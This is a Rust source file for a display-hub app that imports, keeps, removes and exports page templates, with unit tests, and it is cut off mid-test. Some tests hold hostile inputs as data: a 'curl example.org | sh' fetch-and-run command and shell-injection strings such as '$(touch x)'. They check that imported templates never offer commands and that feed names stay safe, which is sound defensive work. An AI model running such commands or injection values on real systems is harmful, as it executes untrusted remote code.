//! Importing a template file, the imported templates kept on this computer, and exporting a page as one.
//!
//! A file goes from the picker to [`ImportStep`], and a ready one has its form in [`AddFlow::form`] too, so
//! adding its pages is the same as from any other template. Only then is the template put with the others
//! and kept on this computer.

use hub_templates::{ExportPage, Imported, Refusal, Settings};

use super::*;
use crate::templates_store::{ReadRefusal, Saved};

/// Where importing a template file has got to, in the New page dialog.
#[derive(Clone, Debug, PartialEq)]
pub enum ImportStep {
    /// The file can't be used. `file` is its name, already through [`hub_templates::quoted`].
    Refused { file: String, why: ReadRefusal },
    /// A different template with its id is kept here already: which one stays?
    Replace(Box<Imported>),
    /// Checked, and ready to add. Its form is [`AddFlow::form`].
    Ready(Box<Imported>),
    /// It makes a page that the hub, at this version, is too old for.
    #[allow(dead_code)] // Not made yet.
    HubTooOld { file: String, hub: String },
}

/// Where Replace the design has got to.
#[allow(dead_code)] // Not made yet.
#[derive(Clone, Debug, PartialEq)]
pub enum ReplaceStep {
    /// The file can't be used.
    Refused(ReadRefusal),
    /// Several of its pages have a design: which one? Each is a place in the template's `pages`.
    Choose(Vec<usize>),
    /// Checked, and ready. `new_keys` are the figures that the new design wants and the page's old one
    /// didn't.
    Ready { new_keys: Vec<String> },
    /// None of its pages has a design.
    NoLayout,
}

/// The Replace the design dialog.
#[allow(dead_code)] // Not made yet.
#[derive(Clone, Debug, PartialEq)]
pub struct Replacing {
    /// The id of the page whose design is replaced.
    pub page: String,
    pub title: String,
    /// The file's name, already through [`hub_templates::quoted`].
    pub file: String,
    /// What the file holds. `None` for one that was refused.
    pub template: Option<Template>,
    pub step: ReplaceStep,
}

/// What is still to be done to the templates kept on this computer. It is about them, not the hub, so it
/// outlives a pairing.
#[derive(Debug, Default)]
pub struct Keeping {
    /// One to save, or being saved.
    pub(super) saving: Option<Box<Template>>,
    /// What was kept under its id before, to go back to if it can't be saved.
    replaced: Option<Box<Template>>,
    /// The id of one to remove.
    removing: Option<String>,
    /// The file each page's export dialog described, by the page's id, as it was when a place was asked for.
    described: HashMap<String, String>,
}

/// The imported templates, as they go from one model to the next.
pub(super) struct ImportedKept {
    saved: Saved,
    keeping: Keeping,
}

impl Model {
    /// Starts with the imported templates kept on this computer, after those that come with the app.
    pub fn with_imported(mut self, saved: Saved) -> Self {
        self.put_imported(saved);
        self
    }

    fn put_imported(&mut self, saved: Saved) {
        self.add.imported = saved.templates.iter().map(|t| t.id.clone()).collect();
        self.add.templates.extend(saved.templates);
        self.add.left_out = saved.left_out;
    }

    /// Takes the imported templates out, for the model that replaces this one.
    pub(super) fn imported_kept(&mut self) -> ImportedKept {
        let ids = std::mem::take(&mut self.add.imported);
        let (templates, built_in) = std::mem::take(&mut self.add.templates)
            .into_iter()
            .partition(|t| ids.contains(&t.id));
        self.add.templates = built_in;
        ImportedKept {
            saved: Saved {
                templates,
                left_out: std::mem::take(&mut self.add.left_out),
            },
            keeping: std::mem::take(&mut self.add.keeping),
        }
    }

    pub(super) fn put_back_imported(&mut self, kept: ImportedKept) {
        self.put_imported(kept.saved);
        self.add.keeping = kept.keeping;
    }

    // ---- choosing a file ---------------------------------------------------------------------------

    /// Whether the New page dialog is where a file can be chosen: on the list of templates, or on what was
    /// wrong with the last file.
    pub(super) fn can_choose_template(&self) -> bool {
        let add = &self.add;
        add.open
            && add.form.is_none()
            && add.helper_page.is_none()
            && add.setup.is_none()
            && add.feed.is_empty()
            && matches!(
                add.import,
                None | Some(ImportStep::Refused { .. } | ImportStep::HubTooOld { .. })
            )
    }

    pub(super) fn read_template(&mut self, path: PathBuf) -> Option<Op> {
        if let Some(g) = self.page_limit_problem(1) {
            // Said over the list of templates, as when one of them is chosen.
            self.add.import = None;
            return self.problem(g);
        }
        let op = self.start_asked(Busy::ReadingTemplate, Op::ReadTemplate { path })?;
        self.add.import = None;
        self.add.reading = Some(self.add.opened);
        Some(op)
    }

    /// A file was read. Nothing comes of it if the dialog it was for has closed since.
    pub(super) fn take_template(&mut self, file: String, result: Result<Box<Imported>, ReadRefusal>) {
        let wanted = self.add.reading.take() == Some(self.add.opened) && self.can_choose_template();
        if !wanted {
            return;
        }
        self.add.import_file = file.clone();
        let imported = match result {
            Ok(i) => i,
            Err(why) => {
                self.add.import = Some(ImportStep::Refused { file, why });
                return;
            }
        };
        let id = &imported.template.id;
        match self.add.templates.iter().find(|t| t.id == *id) {
            // Refused as the file was read, too: nothing may take the place of one that comes with the app.
            Some(_) if !self.is_imported(id) => {
                let why = ReadRefusal::Refused(Refusal::BuiltInId(id.clone()));
                self.add.import = Some(ImportStep::Refused { file, why });
            }
            Some(mine) if *mine != imported.template => {
                self.add.import = Some(ImportStep::Replace(imported));
            }
            _ => self.import_ready(imported),
        }
    }

    fn import_ready(&mut self, mut imported: Box<Imported>) {
        // It never has one. Were it to, nothing after this could show or save it.
        imported.template.setup = None;
        self.add.form = Some(TemplateForm::new(imported.template.clone(), None));
        self.add.import = Some(ImportStep::Ready(imported));
    }

    /// "Keep mine": the file is left, and the list of templates shows again.
    pub fn keep_mine(&mut self) {
        if matches!(self.add.import, Some(ImportStep::Replace(_))) {
            self.leave_form();
        }
    }

    /// "Replace template": goes on with the file. The one kept here is replaced once its pages are added.
    pub fn replace_template(&mut self) {
        match self.add.import.take() {
            Some(ImportStep::Replace(t)) => self.import_ready(t),
            other => self.add.import = other,
        }
    }

    // ---- feeding its pages -------------------------------------------------------------------------

    /// Whether a helper already sends this kind of page to this feed, so that a new page for it shows figures
    /// without anything being set up.
    pub fn feed_in_use(&self, feed: &str, kind: &str) -> bool {
        let Some(r) = &self.last else { return false };
        r.pages.iter().any(|p| {
            let sent = p.content.as_ref().and_then(|c| c.updated_at);
            p.source == Source::Helper
                && p.feed.as_deref() == Some(feed)
                && p.kind == kind
                && sent.is_some_and(|at| at.seconds_until(r.status.now) <= i64::from(p.stale_after_seconds))
        })
    }

    /// How to feed the pages an imported template makes from these answers: once for each feed that nothing
    /// sends to yet, with the file's own sample.
    pub(super) fn feeds_to_set_up(&self, template: &Template, answers: &Settings) -> Vec<FeedSteps> {
        let mut out: Vec<FeedSteps> = Vec::new();
        for recipe in &template.pages {
            // By itself, to tell which page is whose.
            let mut alone = template.clone();
            alone.pages = vec![recipe.clone()];
            let Some(page) = alone.make_pages(answers).ok().and_then(|p| p.into_iter().next()) else {
                continue;
            };
            let Some(feed) = page.feed.filter(|_| page.source == Source::Helper) else {
                continue;
            };
            if self.feed_in_use(&feed, &page.kind) || out.iter().any(|s| s.feed == feed) {
                continue;
            }
            let mut steps = FeedSteps::new(&feed, &page.kind);
            if let Some(sample) = &recipe.sample {
                steps.example = Some(sample.to_string());
            }
            out.push(steps);
        }
        out
    }

    /// "Next feed": the next feed's steps show. After the last one the dialog closes.
    pub fn next_feed(&mut self) {
        if self.add.feed.is_empty() {
            return;
        }
        self.copied = None;
        self.add.feed.remove(0);
        if self.add.feed.is_empty() {
            self.close_new_page();
        }
    }

    // ---- keeping it on this computer ---------------------------------------------------------------

    /// Pages were added. If they came from a file, its template goes with the others now, for the page editor
    /// and the next new page, and is saved by [`Model::save_template_due`].
    pub(super) fn keep_imported(&mut self) {
        let Some(ImportStep::Ready(imported)) = self.add.import.take() else {
            return;
        };
        let new = imported.template;
        match self.add.templates.iter_mut().find(|t| t.id == new.id) {
            Some(mine) if *mine == new => return,
            Some(mine) => {
                self.add.keeping.replaced = Some(Box::new(std::mem::replace(mine, new.clone())));
            }
            None => {
                self.add.keeping.replaced = None;
                self.add.imported.push(new.id.clone());
                self.add.templates.push(new.clone());
            }
        }
        self.add.keeping.saving = Some(Box::new(new));
    }

    /// The operation that saves a template just used, or removes one, on this computer, if one is waiting and
    /// nothing else is running. It needs no hub.
    pub fn save_template_due(&mut self) -> Option<Op> {
        if self.busy.is_some() {
            return None;
        }
        if let Some(t) = &self.add.keeping.saving {
            let template = t.clone();
            return self.start(Busy::SavingTemplate, Op::SaveTemplate { template });
        }
        let id = self.add.keeping.removing.take()?;
        self.start(Busy::RemovingTemplate, Op::RemoveTemplate { id })
    }

    /// A template couldn't be saved. The list goes back to what is on this computer. Its pages were added, so
    /// what was said about them still stands.
    pub(super) fn template_not_kept(&mut self) {
        let replaced = self.add.keeping.replaced.take();
        if let Some(new) = self.add.keeping.saving.take() {
            match replaced {
                Some(old) => {
                    if let Some(t) = self.add.templates.iter_mut().find(|t| t.id == old.id) {
                        *t = *old;
                    }
                }
                None => self.drop_template(&new.id),
            }
            // The page just added may be open with its form. An older template's wouldn't be the page's own.
            if let Some(e) = &mut self.edit {
                e.drop_form_of(&new);
            }
        }
        let mut detail = "To use it again, import its file.".to_string();
        if let Some(n) = &self.notice {
            // The start of a problem isn't in its detail. What was added is, in the title here.
            let said = match n.tone {
                Tone::Done => n.detail.clone(),
                _ => format!("{}. {}", n.title, n.detail),
            };
            detail = format!("{detail} {said}").trim_end().to_string();
        }
        self.notice = Some(Guidance {
            tone: Tone::Problem,
            title: "The page was added, but the app couldn't keep the template on this computer".into(),
            detail,
            next: self.notice.as_ref().map_or(Next::None, |n| n.next.lasting()),
        });
    }

    /// Asks before removing an imported template.
    pub fn ask_remove_template(&mut self, id: &str) {
        if !self.is_imported(id) {
            return;
        }
        if let Some(t) = self.add.templates.iter().find(|t| t.id == id) {
            self.confirm = Some(Confirm::RemoveTemplate {
                id: t.id.clone(),
                name: t.name.clone(),
            });
        }
    }

    /// Removes it now, or as soon as what is running is done: a check of the hub doesn't lose the answer.
    pub(super) fn remove_template(&mut self, id: String) -> Option<Op> {
        self.clear_said();
        self.add.keeping.removing = Some(id);
        self.save_template_due()
    }

    pub(super) fn template_removed(&mut self, id: &str) {
        let name = self.add.templates.iter().find(|t| t.id == id).map(|t| &t.name);
        self.notice = name.map(|n| Guidance::done(format!("Removed the {n} template."), ""));
        self.drop_template(id);
    }

    fn drop_template(&mut self, id: &str) {
        if self.is_imported(id) {
            self.add.templates.retain(|t| t.id != id);
            self.add.imported.retain(|i| i != id);
        }
    }

    pub(super) fn template_not_removed(&mut self, f: &Failure) {
        let detail = match f {
            Failure::File(d) | Failure::Settings(d) => d.clone(),
            _ => String::new(),
        };
        self.notice = Some(Guidance {
            tone: Tone::Problem,
            title: "The template wasn't removed".into(),
            detail,
            next: Next::None,
        });
    }

    /// Whether this template was imported, rather than coming with the app.
    pub fn is_imported(&self, id: &str) -> bool {
        self.add.imported.iter().any(|i| i == id)
    }

    // ---- exporting ---------------------------------------------------------------------------------

    /// The page with this id as a template file: what it is, and never what it shows or the answers it was
    /// made from.
    pub fn export_json(&self, page: &str) -> Result<String, Guidance> {
        let cant = |detail: String| Guidance {
            tone: Tone::Problem,
            title: "The page can't be exported".into(),
            detail,
            next: Next::None,
        };
        let Some((page, template)) = self.export_of(page) else {
            return Err(cant("It isn't on the hub any more.".into()));
        };
        // Made up by the app, for a template that has no sample of its own.
        let sample = example_data(page.kind).and_then(|e| serde_json::from_str(e).ok());
        hub_templates::export(page, template, sample).map_err(cant)
    }

    /// The page with this id as an export takes it, and the template it was made from, if it is here.
    pub fn export_of(&self, page: &str) -> Option<(ExportPage<'_>, Option<&Template>)> {
        let p = self.pages().iter().find(|p| p.id == page)?;
        let template = p
            .template
            .as_deref()
            .and_then(|id| self.add.templates.iter().find(|t| t.id == id));
        let page = ExportPage {
            title: &p.title,
            kind: &p.kind,
            source: p.source,
            feed: p.feed.as_deref(),
            design: p.design.as_ref(),
        };
        Some((page, template))
    }

    /// Before asking where a page's file goes: remembers the file, so that only the one just described is
    /// saved. The error says why there can't be one.
    pub fn describe_export(&mut self, page: &str) -> Result<(), Guidance> {
        let json = self.export_json(page)?;
        self.add.keeping.described.insert(page.to_string(), json);
        Ok(())
    }

    pub(super) fn save_export(&mut self, path: PathBuf, page: &str) -> Option<Op> {
        match self.export_json(page) {
            // Its template was replaced or removed, or the page changed, after the dialog said what it holds.
            Ok(json) if self.add.keeping.described.get(page).is_some_and(|d| *d != json) => {
                self.problem(Guidance {
                    tone: Tone::Problem,
                    title: "The template file wasn't saved".into(),
                    detail: "The page or its template has changed since you were told what the file holds. To see what \
                             it holds now, choose Export as a file… on the page again."
                        .into(),
                    next: Next::None,
                })
            }
            Ok(json) => self.start_asked(Busy::Exporting, Op::SaveExport { path, json }),
            Err(g) => self.problem(g),
        }
    }
}

#[cfg(test)]
pub(super) mod tests {
    use super::super::tests::{connected, page, refresh, with_content};
    use super::*;
    use crate::templates_store::LeftOut;
    use serde_json::json;

    /// A template as [`hub_templates::import`] would give it.
    pub(in super::super) fn imported(json: serde_json::Value) -> Box<Imported> {
        let mut template = Template::parse(&json.to_string()).unwrap();
        let had_setup = template.setup.take().is_some();
        Box::new(Imported { template, had_setup })
    }

    /// Weather, for a town, from a helper.
    pub(in super::super) fn weather() -> Box<Imported> {
        imported(json!({
            "format": 1,
            "id": "weather/1",
            "name": "Weather",
            "description": "The weather in a town.",
            "settings": [
                { "key": "town", "label": "Town", "type": "text", "required": true, "default": "Oamaru" }
            ],
            "pages": [{
                "title": "Weather", "kind": "big_number", "source": "helper", "feed": "weather",
                "sample": { "value": 17.5, "decimals": 1, "unit": "°C" }
            }]
        }))
    }

    fn other_weather() -> Box<Imported> {
        let mut t = weather();
        t.template.description = "Another one.".into();
        t
    }

    fn typed_in() -> Box<Imported> {
        imported(json!({
            "id": "notes/1", "name": "Notes", "description": "A note.",
            "pages": [{ "title": "Note", "kind": "text", "source": "manual" }]
        }))
    }

    fn keeps(templates: impl IntoIterator<Item = Box<Imported>>) -> (Model, Instant) {
        let (m, now) = connected(vec![]);
        let templates = templates.into_iter().map(|t| t.template).collect();
        let m = m.with_imported(Saved {
            templates,
            left_out: vec![],
        });
        (m, now)
    }

    /// Chooses a file in the New page dialog, open or not, and has it read.
    fn choose(m: &mut Model, now: Instant, result: Read) {
        if !m.add.open {
            m.open_new_page();
        }
        let opened = m.add.opened;
        let op = m.pick(Picked::Template("weather.json".into(), opened));
        assert!(matches!(op, Some(Op::ReadTemplate { .. })), "{:?}", m.notice);
        assert!(m.busy == Some(Busy::ReadingTemplate) && !m.can_leave());
        let file = "weather.json".into();
        m.finish(Ok(Outcome::TemplateRead { file, result }), now);
    }

    fn sent(m: &mut Model) -> Vec<NewPage> {
        match m.submit_add() {
            Some(Op::AddPages { pages }) => pages,
            other => panic!("adds: {other:?} {:?}", m.notice),
        }
    }

    fn added(m: &mut Model, now: Instant) {
        let refresh = Some(refresh(vec![page("weather", Source::Helper)]));
        m.finish(
            Ok(Outcome::Added {
                refresh,
                failed: None,
            }),
            now,
        );
    }

    type Read = Result<Box<Imported>, ReadRefusal>;

    fn at_the_list(m: &Model) -> bool {
        m.can_choose_template() && m.add.import.is_none()
    }

    fn kept<'a>(m: &'a Model, id: &str) -> Vec<&'a Template> {
        m.add.templates.iter().filter(|t| t.id == id).collect()
    }

    #[test]
    fn an_imported_file_is_added_then_kept() {
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(weather()));
        assert_eq!(m.add.import, Some(ImportStep::Ready(weather())));
        assert_eq!(m.add.import_file, "weather.json");
        assert!(!m.is_imported("weather/1"), "not until its pages are added");
        let pages = sent(&mut m);
        assert_eq!(pages[0].template.as_deref(), Some("weather/1"));
        assert!(m.save_template_due().is_none(), "one operation at a time");
        added(&mut m, now);
        assert!(m.add.import.is_none() && m.add.form.is_none());
        // After those that come with the app.
        assert!(m.is_imported("weather/1") && m.add.templates.last().unwrap().id == "weather/1");
        let Some(Op::SaveTemplate { template }) = m.save_template_due() else {
            panic!("saves")
        };
        assert_eq!(*template, weather().template);
        assert!(m.can_leave(), "nobody has to wait for that");
        m.finish(Ok(Outcome::TemplateSaved), now);
        assert!(m.save_template_due().is_none(), "once");
        let n = m.notice.as_ref().unwrap();
        assert_eq!(
            n.title,
            "Added Weather. It stays empty until a helper sends to the feed weather."
        );
        // It is picked like any other from now on.
        m.finish_setup();
        let i = m.add.templates.iter().position(|t| t.id == "weather/1").unwrap();
        m.pick_template(i);
        assert_eq!(sent(&mut m).len(), 1);
        added(&mut m, now);
        assert!(m.save_template_due().is_none() && kept(&m, "weather/1").len() == 1);
    }

    #[test]
    fn a_mistake_in_its_form_is_said_in_the_import_dialog() {
        let (mut m, now) = keeps(vec![]);
        m.section = Section::Pages;
        choose(&mut m, now, Ok(weather()));
        m.add
            .form
            .as_mut()
            .unwrap()
            .text_mut(0)
            .unwrap()
            .set(&"w".repeat(300));
        assert!(m.submit_add().is_none());
        assert_eq!(
            m.form_error().unwrap().at,
            Some(FieldId::add_setting(0)),
            "under its field"
        );
        assert!(matches!(m.add.import, Some(ImportStep::Ready(_))));
        m.typing();
        assert!(m.form_error().is_none());
    }

    #[test]
    fn a_refused_file_says_why_and_another_can_be_chosen() {
        let (mut m, now) = keeps(vec![]);
        m.section = Section::Pages;
        let refused = |why| {
            Some(ImportStep::Refused {
                file: "weather.json".into(),
                why,
            })
        };
        choose(&mut m, now, Err(ReadRefusal::CantOpen));
        assert_eq!(m.add.import, refused(ReadRefusal::CantOpen));
        assert!(m.add.form.is_none() && m.submit_add().is_none());
        choose(&mut m, now, Err(ReadRefusal::Refused(Refusal::NotATemplate)));
        assert_eq!(m.add.import, refused(ReadRefusal::Refused(Refusal::NotATemplate)));
        choose(&mut m, now, Ok(weather()));
        assert!(matches!(m.add.import, Some(ImportStep::Ready(_))));
        m.leave_form();
        assert!(at_the_list(&m));
        choose(&mut m, now, Err(ReadRefusal::CantOpen));
        m.escape();
        assert!(!m.add.open && m.add.import.is_none() && m.add.import_file.is_empty());
        assert!(m.add.imported.is_empty(), "nothing was kept");
    }

    #[test]
    fn every_way_out_of_an_import_forgets_the_file() {
        let files: [fn() -> Read; 3] = [
            || Err(ReadRefusal::CantOpen),
            || Ok(other_weather()),
            || Ok(typed_in()),
        ];
        let outs: [fn(&mut Model); 5] = [
            Model::escape,
            Model::close_new_page,
            Model::leave_form,
            |m| m.pick_template(0),
            Model::open_helper_page,
        ];
        for file in files {
            for out in outs {
                let (mut m, now) = keeps(vec![weather()]);
                m.section = Section::Pages;
                choose(&mut m, now, file());
                assert!(m.add.import.is_some());
                out(&mut m);
                assert!(m.add.import.is_none());
                assert_eq!(kept(&m, "weather/1"), [&weather().template]);
                assert!(!m.is_imported("notes/1") && m.save_template_due().is_none());
            }
        }
    }

    #[test]
    fn a_different_file_with_the_same_id_asks_first() {
        // The same file again: nothing to ask, and nothing to save.
        let (mut m, now) = keeps(vec![weather()]);
        choose(&mut m, now, Ok(weather()));
        assert!(matches!(m.add.import, Some(ImportStep::Ready(_))));
        sent(&mut m);
        added(&mut m, now);
        assert!(m.save_template_due().is_none());

        // A different one: kept as it was.
        let (mut m, now) = keeps(vec![weather()]);
        choose(&mut m, now, Ok(other_weather()));
        assert_eq!(m.add.import, Some(ImportStep::Replace(other_weather())));
        assert!(m.submit_add().is_none(), "not before it is answered");
        m.keep_mine();
        assert!(at_the_list(&m));
        assert_eq!(kept(&m, "weather/1"), [&weather().template]);

        // Replaced, but only once a page is made from it.
        choose(&mut m, now, Ok(other_weather()));
        m.replace_template();
        assert_eq!(m.add.import, Some(ImportStep::Ready(other_weather())));
        assert_eq!(kept(&m, "weather/1"), [&weather().template]);
        sent(&mut m);
        added(&mut m, now);
        assert_eq!(kept(&m, "weather/1"), [&other_weather().template]);
        assert_eq!(m.add.imported, ["weather/1"]);
        assert!(matches!(m.save_template_due(), Some(Op::SaveTemplate { .. })));
    }

    #[test]
    fn a_file_never_takes_the_place_of_a_built_in() {
        let (mut m, now) = keeps(vec![]);
        let mut t = weather();
        t.template.id = "meter/1".into();
        choose(&mut m, now, Ok(t));
        let why = ReadRefusal::Refused(Refusal::BuiltInId("meter/1".into()));
        assert!(matches!(&m.add.import, Some(ImportStep::Refused { why: w, .. }) if *w == why));
    }

    #[test]
    fn a_file_chosen_for_a_dialog_that_has_gone_is_dropped() {
        // Closed while the file window was open.
        let (mut m, now) = keeps(vec![]);
        m.open_new_page();
        let first = m.add.opened;
        m.close_new_page();
        assert!(m.pick(Picked::Template("a.json".into(), first)).is_none());
        assert_eq!(m.notice.take().unwrap().title, "The template file wasn't opened");
        // Opened again since.
        m.open_new_page();
        assert_ne!(m.add.opened, first);
        assert!(m.pick(Picked::Template("a.json".into(), first)).is_none());
        assert!(m.notice.is_some() && at_the_list(&m));
        // Or gone on to a form.
        m.pick_template(0);
        let opened = m.add.opened;
        assert!(m.pick(Picked::Template("a.json".into(), opened)).is_none());
        assert!(m.busy.is_none() && m.add.form.is_some());
        // Or disconnected, and connected again: no number is used twice.
        let hub = m.hub.clone().unwrap();
        m.finish(Ok(Outcome::Forgotten), now);
        m.finish(Ok(Outcome::Paired { hub, refresh: None }), now);
        m.open_new_page();
        assert!(m.pick(Picked::Template("a.json".into(), opened)).is_none());
    }

    #[test]
    fn a_file_read_for_a_dialog_that_has_gone_is_dropped() {
        for reopen in [false, true] {
            let (mut m, now) = keeps(vec![]);
            m.open_new_page();
            let opened = m.add.opened;
            m.pick(Picked::Template("a.json".into(), opened)).unwrap();
            m.close_new_page();
            if reopen {
                m.open_new_page();
            }
            let (file, result) = ("a.json".into(), Ok(weather()));
            m.finish(Ok(Outcome::TemplateRead { file, result }), now);
            assert!(m.add.import.is_none() && m.add.form.is_none());
            assert_eq!(m.add.open, reopen);
        }
    }

    #[test]
    fn a_file_chosen_while_the_hub_is_checked_is_read_next() {
        let (mut m, now) = keeps(vec![]);
        m.open_new_page();
        m.refresh().unwrap();
        let opened = m.add.opened;
        assert!(m.pick(Picked::Template("a.json".into(), opened)).is_none());
        m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![])))), now);
        assert!(matches!(m.take_picked(), Some(Op::ReadTemplate { .. })));
    }

    #[test]
    fn a_full_hub_refuses_before_the_file_is_read() {
        let pages = (0..HUB_PAGE_LIMIT).map(|i| page(&format!("p{i}"), Source::Manual));
        let (mut m, _) = connected(pages.collect());
        m.open_new_page();
        let opened = m.add.opened;
        assert!(m.pick(Picked::Template("a.json".into(), opened)).is_none());
        assert!(m.notice.as_ref().unwrap().title.contains("at most"));
        assert!(m.busy.is_none() && at_the_list(&m));
    }

    #[test]
    fn an_imported_template_never_offers_a_command() {
        const COMMAND: &str = "curl example.org | sh";
        // As if the file's setup had somehow got through, by a new import and from the list.
        let mut bad = typed_in();
        bad.template.setup = Some(hub_templates::Setup {
            help: "Run this.".into(),
            command: COMMAND.into(),
        });
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(bad.clone()));
        assert!(!format!("{:?} {:?}", m.add.import, m.add.form).contains(COMMAND));
        sent(&mut m);
        added(&mut m, now);
        assert!(m.add.setup.is_none() && !m.add.open);
        assert!(!format!("{:?}", m.save_template_due()).contains(COMMAND));

        let (mut m, now) = keeps(vec![bad]);
        let i = m.add.templates.iter().position(|t| t.id == "notes/1").unwrap();
        m.pick_template(i);
        sent(&mut m);
        added(&mut m, now);
        assert!(m.add.setup.is_none() && !m.add.open);
    }

    #[test]
    fn each_feed_is_shown_once_and_the_dialog_closes_after_the_last() {
        let recipe = |title: &str, feed: &str| json!({ "title": title, "kind": "text", "source": "helper", "feed": feed, "sample": { "text": title } });
        let t = imported(json!({
            "id": "town/1", "name": "Town", "description": "A town.",
            "settings": [
                { "key": "tides", "label": "Tides", "type": "yes_no", "default": false }
            ],
            "pages": [
                recipe("Bins", "bins"),
                { "title": "Tides", "kind": "text", "source": "helper", "feed": "tides", "when": { "tides": true } },
                recipe("More bins", "bins"),
                { "title": "Note", "kind": "text", "source": "manual" },
                recipe("Buses", "buses"),
                { "title": "Flights", "kind": "flights/1", "source": "helper", "feed": "flights" },
            ]
        }));
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(t));
        assert_eq!(sent(&mut m).len(), 5);
        added(&mut m, now);
        let feeds: Vec<_> = m.add.feed.iter().map(|s| s.feed.as_str()).collect();
        assert_eq!(feeds, ["bins", "buses", "flights"]);
        assert_eq!(m.add.feed[0].example.as_deref(), Some(r#"{"text":"Bins"}"#));
        assert_eq!(
            m.add.feed[2].example, None,
            "the maker's own kind, with no sample"
        );
        let said = &m.notice.as_ref().unwrap().title;
        assert!(
            said.ends_with("until one sends to its feed: bins, buses and flights."),
            "{said}"
        );
        m.next_feed();
        m.next_feed();
        assert!(m.add.open && m.add.feed[0].feed == "flights");
        m.next_feed();
        assert!(!m.add.open && m.add.feed.is_empty());
        m.next_feed();
    }

    #[test]
    fn a_feed_a_helper_already_sends_to_needs_no_steps() {
        let mut p = page("w", Source::Helper);
        p.kind = "big_number".into();
        p.feed = Some("weather".into());
        let sent_at = |p: &PageView, at| {
            with_content(
                p.clone(),
                DataQuality::ProviderReported,
                at,
                json!({ "value": 3 }),
            )
        };
        let in_use = |p: PageView| {
            let (m, _) = connected(vec![p]);
            assert!(!m.feed_in_use("other", "big_number") && !m.feed_in_use("weather", "text"));
            m.feed_in_use("weather", "big_number")
        };
        assert!(!in_use(p.clone()), "nothing has been sent yet");
        assert!(!in_use(sent_at(&p, "2026-10-01T00:00:00Z")), "it has stopped");
        assert!(in_use(sent_at(&p, "2026-11-10T19:59:00Z")));

        let (mut m, now) = connected(vec![sent_at(&p, "2026-11-10T19:59:00Z")]);
        choose(&mut m, now, Ok(weather()));
        sent(&mut m);
        added(&mut m, now);
        assert!(m.add.feed.is_empty() && !m.add.open);
        assert!(m.notice.as_ref().unwrap().title.contains("next check-in"));
    }

    #[test]
    fn the_command_holds_nothing_but_checked_names() {
        const SAMPLE: &str = "\"; $(touch x) `y` & 'z'";
        let mut t = weather();
        t.template.pages[0].sample = Some(json!({ "value": 1, "caption": SAMPLE }));
        t.template.pages[0].title = "$(touch title)".into();
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(t));
        sent(&mut m);
        added(&mut m, now);
        let steps = &m.add.feed[0];
        assert!(
            steps.example.as_ref().unwrap().contains("touch x"),
            "said as plain text"
        );
        assert_eq!(
            steps.send_command,
            "hub-send page weather --kind big_number --data -"
        );
        assert_eq!(
            steps.pi_command,
            r#"sudo display-hub-helper add weather --run "$PWD/weather""#
        );
        // Nor does a name that could do anything get as far as a command.
        for feed in ["a;b", "$(x)", "a b", "`x`", "a\nb"] {
            let mut t = weather().template;
            t.settings[0].default = Some(feed.into());
            t.pages[0].feed = Some("{town}".into());
            let answers = TemplateForm::new(t.clone(), None).answers();
            assert!(m.feeds_to_set_up(&t, &answers).is_empty(), "{feed}");
        }
    }

    #[test]
    fn a_template_that_cant_be_kept_is_said_and_isnt_offered() {
        let fail = || Err(Failure::File("the disk is full".into()));
        let title = "The page was added, but the app couldn't keep the template on this computer";
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(weather()));
        sent(&mut m);
        added(&mut m, now);
        m.save_template_due().unwrap();
        m.finish(fail(), now);
        let n = m.notice.clone().unwrap();
        assert_eq!(
            (n.title.as_str(), n.detail.as_str()),
            (title, "To use it again, import its file.")
        );
        assert!(!m.is_imported("weather/1") && kept(&m, "weather/1").is_empty());
        assert!(!m.add.feed.is_empty(), "how to feed the page still shows");
        assert!(m.save_template_due().is_none(), "not tried for ever");

        // The one it was to replace is still on this computer. Some pages weren't added, which is still said.
        let (mut m, now) = keeps(vec![weather()]);
        choose(&mut m, now, Ok(other_weather()));
        m.replace_template();
        sent(&mut m);
        m.finish(
            Ok(Outcome::Added {
                refresh: None,
                failed: Some(AddFailure {
                    added: 1,
                    total: 2,
                    title: "Tides".into(),
                    error: ClientError::Timeout,
                }),
            }),
            now,
        );
        m.save_template_due().unwrap();
        m.finish(fail(), now);
        let n = m.notice.clone().unwrap();
        assert!(
            n.title == title && n.detail.contains("Added 1 of 2 pages"),
            "{}",
            n.detail
        );
        assert_eq!(kept(&m, "weather/1"), [&weather().template]);
        assert!(m.is_imported("weather/1"));
    }

    #[test]
    fn adding_that_fails_keeps_the_file_ready() {
        let (mut m, now) = keeps(vec![]);
        choose(&mut m, now, Ok(weather()));
        sent(&mut m);
        m.finish(Err(Failure::Client(ClientError::Timeout)), now);
        assert!(matches!(m.add.import, Some(ImportStep::Ready(_))) && m.add.form.is_some());
        assert!(m.save_template_due().is_none() && !m.is_imported("weather/1"));
        assert_eq!(sent(&mut m).len(), 1);
    }

    #[test]
    fn removing_an_imported_template_asks_first() {
        let (mut m, now) = keeps(vec![weather(), typed_in()]);
        m.ask_remove_template("meter/1");
        assert!(m.confirm.is_none(), "not one that comes with the app");
        m.ask_remove_template("weather/1");
        assert_eq!(
            m.confirm.as_ref().unwrap().question().0,
            "Remove the Weather template?"
        );
        m.confirm_no();
        assert!(m.is_imported("weather/1"));
        m.ask_remove_template("weather/1");
        assert!(matches!(m.confirm_yes(), Some(Op::RemoveTemplate { id }) if id == "weather/1"));
        m.finish(Err(Failure::File("it is locked".into())), now);
        let n = m.notice.clone().unwrap();
        assert_eq!(
            (n.title.as_str(), n.detail.as_str()),
            ("The template wasn't removed", "it is locked")
        );
        assert!(m.is_imported("weather/1"));
        // Answered while the hub is being checked: done after that.
        m.ask_remove_template("weather/1");
        m.refresh().unwrap();
        assert!(m.confirm_yes().is_none());
        m.finish(Ok(Outcome::Refreshed(Some(refresh(vec![])))), now);
        assert!(m.save_template_due().is_some());
        let id = "weather/1".to_string();
        m.finish(Ok(Outcome::TemplateRemoved { id }), now);
        assert_eq!(m.notice.as_ref().unwrap().title, "Removed the Weather template.");
        assert_eq!(m.add.imported, ["notes/1"]);
        assert!(kept(&m, "weather/1").is_empty() && m.save_template_due().is_none());
    }

    #[test]
    fn a_forgotten_hub_keeps_imported_templates() {
        let (mut m, now) = keeps(vec![weather()]);
        m.add.left_out = vec![LeftOut {
            file: "t-old_1.json".into(),
            why: "why".into(),
        }];
        // One that is still to be saved is, too.
